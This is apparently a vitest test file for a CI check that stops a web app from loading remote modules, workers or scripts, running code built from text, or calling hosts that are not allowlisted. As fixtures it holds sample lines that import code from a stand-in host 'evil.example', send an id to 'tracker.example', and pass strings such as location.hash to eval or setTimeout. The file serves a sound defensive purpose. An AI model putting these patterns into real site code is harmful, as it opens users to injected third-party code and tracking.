// The remote-code policy (issue #70): no module, worker or script from another host, no code made from text, and only
// allowlisted hosts in the code the site serves (scripts/check_remote_code.mjs). The first test is the CI check over packages/app/site/;
// the others show what each rule catches, including the exact lines that loaded fzstd, Pyodide and clipper-lib from a CDN
// before #70.
import { describe, expect, it } from 'vitest';
import { ALLOWED_HOSTS, definesFunction, scanText, scanTree, servedFiles, stripComments } from '../../../scripts/check_remote_code.mjs';

const rules = (file: string, text: string) => scanText(file, text).map((f) => f.rule);

describe('packages/app/site/ serves no remote code', () => {
  it('has no findings (this is the CI check)', () => {
    const files = servedFiles();
    expect(files).toEqual(
      expect.arrayContaining([
        'packages/app/site/index.html',
        'packages/app/site/ng-hook.js',
        'packages/app/site/zarr.js',
        'packages/app/site/sw.js',
      ]),
    );
    expect(files).toEqual(
      expect.arrayContaining([
        'packages/app/site/vendor/fzstd.js',
        'packages/app/site/vendor/geotiff.js',
        'packages/app/site/vendor/runtime.js',
      ]),
    );
    expect(files.some((f) => f.startsWith('tests/browser/'))).toBe(false);
    expect(scanTree()).toEqual([]);
  });
  it('allows no CDN host', () => {
    for (const h of Object.keys(ALLOWED_HOSTS)) expect(h).not.toMatch(/jsdelivr|unpkg|cdnjs|esm\.sh|skypack|googleapis|cloudflare/);
  });
});

describe('the rules', () => {
  it('catch the lines that loaded third-party code from a CDN before #70', () => {
    expect(rules('packages/app/site/zarr.js', "import * as fz from 'https://cdn.jsdelivr.net/npm/fzstd@0.1.1/esm/index.mjs';")).toEqual([
      'remote module',
      'host not allowed: cdn.jsdelivr.net',
    ]);
    expect(rules('packages/app/site/ng-hook.js', "const PYO = 'https://cdn.jsdelivr.net/pyodide/v314.0.8/full/';")).toEqual([
      'host not allowed: cdn.jsdelivr.net',
    ]);
    expect(rules('packages/app/site/a.js', "const m = { exports: {} }; new Function('module', 'exports', src)(m, m.exports);")).toEqual([
      'code from text',
    ]);
  });
  it('catch every way of loading a module, worker or script from another host', () => {
    const js = [
      "import x from '//evil.example/x.js';",
      "export { y } from 'https://evil.example/y.js';",
      "import 'https://evil.example/side-effect.js';",
      'const m = await import(`https://evil.example/m.js`);',
      "importScripts('https://evil.example/w.js');",
      "new Worker('https://evil.example/w.js', { type: 'module' });",
      "new SharedWorker('//evil.example/s.js');",
    ];
    for (const line of js)
      expect(rules('packages/app/site/a.js', line), line).toContain(
        line.includes('Worker') ? 'remote worker' : line.includes('importScripts') ? 'remote script' : 'remote module',
      );
    expect(rules('packages/app/site/index.html', '<script type="module" src="https://evil.example/a.js"></script>')).toContain(
      'remote script',
    );
    expect(rules('packages/app/site/index.html', '<link rel="modulepreload" href="//evil.example/a.js">')).toContain(
      'remote stylesheet or module',
    );
    expect(rules('packages/app/site/index.html', '<script type="module">import a from "https://evil.example/a.js";</script>')).toContain(
      'remote module',
    );
  });
  it('catch code made from text', () => {
    expect(rules('packages/app/site/a.js', 'const f = eval(text);')).toEqual(['code from text']);
    expect(rules('packages/app/site/a.js', "setTimeout('run()', 10);")).toEqual(['code from text']);
    expect(rules('packages/app/site/a.js', 'const g = new  Function("return 1");')).toEqual(['code from text']);
  });
  it('catch code made from text that the first scan let through: window.eval, Function() without new, a timer given a name (#107)', () => {
    const bad = [
      'const s = text; window.eval(s);',
      "globalThis['eval'](s);",
      'self.eval(s);',
      'const f = Function(s);',
      'const g = window.Function("a", s);',
      'const s = "tick()"; setTimeout(s, 10);',
      'setInterval(code);',
      'const tick = "tick()"; function tock() {} setTimeout(tick, 10);', // a function of another name does not count
    ];
    for (const line of bad) expect(rules('packages/app/site/a.js', line), line).toEqual(['code from text']);
    // the same in an inline script of a page
    expect(
      rules('packages/app/site/index.html', '<script type="module">const s = location.hash.slice(1); setTimeout(s, 0);</script>'),
    ).toEqual(['code from text']);
    expect(rules('packages/app/site/index.html', '<script>window.eval(name)</script>')).toEqual(['code from text']);
  });
  it('allow a timer given a function this file defines, and names that only look like eval or Function', () => {
    const ok = [
      'function checkView() {} setTimeout(checkView, 0);',
      'const tick = () => step(); setInterval(tick, 100);',
      'const later = async function () {}; setTimeout(later, 5);',
      'const sleep = (ms) => new Promise((r) => setTimeout(r, ms));',
      'new Promise((resolve, reject) => setTimeout(reject, 1000));',
      'setTimeout(() => run(), 10); setTimeout(async () => run()); setTimeout(function () {}, 1);',
      'AsyncFunction(1); obj.Function(2); myFunction(3); x.eval(4); evaluate(5); window.evaluate(6);',
    ];
    for (const line of ok) expect(rules('packages/app/site/a.js', line), line).toEqual([]);
    expect(definesFunction('function $go() {}', '$go')).toBe(true);
    expect(definesFunction('const go = "go()"', 'go')).toBe(false);
  });
  it('catch a host that is not allowlisted, or computed, wherever the URL is used', () => {
    expect(rules('packages/app/site/a.js', "fetch('https://tracker.example/pixel?u=' + id);")).toEqual([
      'host not allowed: tracker.example',
    ]);
    expect(rules('packages/app/site/a.js', 'const u = `https://${host}/x`;')).toEqual(['host not allowed: (computed)']);
  });
  it('allow relative and same-site modules, allowlisted data hosts, look-alike names, and URLs in comments', () => {
    const ok = [
      "import * as fz from './vendor/fzstd.js';",
      "const m = await import('../vendor/clipper.js');",
      "const S3 = 'https://dandiarchive.s3.amazonaws.com/zarr/';",
      "const HF = 'https://huggingface.co/datasets/';",
      '// was: https://cdn.jsdelivr.net/npm/fzstd@0.1.1/esm/index.mjs',
      '/* new Function(...) used to run clipper.js; eval( */',
      'const x = retrieval(1); obj.eval(2); const evaluate = 3;',
      'setTimeout(() => run(), 10);',
    ];
    for (const line of ok) expect(rules('packages/app/site/a.js', line), line).toEqual([]);
    expect(
      rules(
        'packages/app/site/index.html',
        '<!-- <script src="https://cdn.example/a.js"></script> --><a href="https://github.com/sensein/allineate">source</a>',
      ),
    ).toEqual([]);
  });
  it('keep line numbers when comments are blanked', () => {
    const text = "// one\n/* two\nthree */\nimport x from 'https://evil.example/x.js';\n";
    expect(stripComments(text).split('\n')).toHaveLength(text.split('\n').length);
    expect(scanText('packages/app/site/a.js', text)[0]).toMatchObject({ line: 4, rule: 'remote module' });
  });
});
